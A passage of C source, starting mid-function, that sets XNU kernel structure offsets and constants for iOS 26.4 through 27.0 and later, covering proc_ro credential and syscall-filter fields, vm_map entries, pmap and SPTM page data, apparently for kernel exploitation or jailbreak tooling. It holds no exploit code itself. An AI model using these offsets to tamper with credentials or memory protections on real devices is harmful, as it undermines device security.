                                                    info->kernelStruct.ipc_space.table = 0x48;
                                                    info->kernelStruct.ipc_port.kobject = 0x50;
                                                    info->kernelStruct.vm_map_entry.flags_xnu_user_debug = 27;
                                                    info->kernelStruct.IOMachPort.object = 0x20;

                                                    // iOS 26.4+
                                                    if (M > 25 || (M == 25 && m >= 4)) {
                                                        if (hasSPTM) {
                                                            // pmap
                                                            info->kernelStruct.pmap.asid = 0x6c + pmapA13A14TXMiOS27Adjust;
                                                            info->kernelStruct.pmap.txm_address_space = 0x88 + pmapA13A14TXMiOS27Adjust;
                                                        }

                                                        // vm_map
                                                        info->kernelStruct.vm_map.hdr   = 0x18;
                                                        info->kernelStruct.vm_map.flags = 0xE8;

                                                        // vm_map_header
                                                        info->kernelStruct.vm_map_header.first    = 0x0;
                                                        info->kernelStruct.vm_map_header.last     = 0x8;
                                                        info->kernelStruct.vm_map_header.nentries = 0x28;

                                                        // vm_map_entry
                                                        info->kernelStruct.vm_map_entry.next =  0x0;
                                                        info->kernelStruct.vm_map_entry.prev =  0x8;
                                                        info->kernelStruct.vm_map_entry.flags = 0x38;

                                                        // iOS 26.5+
                                                        if (M > 25 || (M == 25 && m > 4)) {
                                                            // proc_ro->task_tokens removed in 26.5
                                                            info->kernelStruct.proc_ro.task_tokens            = 0;
                                                            info->kernelStruct.proc_ro.mach_trap_filter_mask -= 0x28;
                                                            info->kernelStruct.proc_ro.mach_kobj_filter_mask -= 0x28;
                                                            info->kernelStruct.proc_ro.t_flags_ro            -= 0x28;

                                                            // iOS 27.0+
                                                            if (M >= 27) {
                                                                info->kernelConstant.PVH_TYPE_MASK = 0x7;
                                                                info->kernelConstant.PVH_HIGH_FLAGS = 0x64C0000000000000ULL;

                                                                // vm_map
                                                                info->kernelStruct.vm_map.hdr   = 0x0;
                                                                info->kernelStruct.vm_map.flags = 0xB0;

                                                                // vm_map_entry
                                                                info->kernelStruct.vm_map_entry.prev                 = 0x4;
                                                                info->kernelStruct.vm_map_entry.next                 = 0x8;
                                                                info->kernelStruct.vm_map_entry.start                = 0x10;
                                                                info->kernelStruct.vm_map_entry.end                  = 0x18;
                                                                info->kernelStruct.vm_map_entry.flags_prot           = 4;
                                                                info->kernelStruct.vm_map_entry.flags_maxprot        = 8;
                                                                info->kernelStruct.vm_map_entry.flags_xnu_user_debug = 23;

                                                                // proc
                                                                info->kernelStruct.proc.flag = 0x444;

                                                                // proc_ro: p_fixed_vfs_resolve_flags added before ucred
                                                                info->kernelStruct.proc_ro.ucred                 += 0x8;
                                                                info->kernelStruct.proc_ro.syscall_filter_mask   += 0x8;
                                                                info->kernelStruct.proc_ro.mach_trap_filter_mask += 0x8;
                                                                info->kernelStruct.proc_ro.mach_kobj_filter_mask += 0x8;
                                                                info->kernelStruct.proc_ro.t_flags_ro            += 0x8;

                                                                if (hasSPTM) {
                                                                    // vm_page
                                                                    info->kernelStruct.vm_page.pv_head = 0x30;
                                                                    info->kernelStruct.vm_page.struct_size = 0x40;
                                                                }
                                                            }
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
}
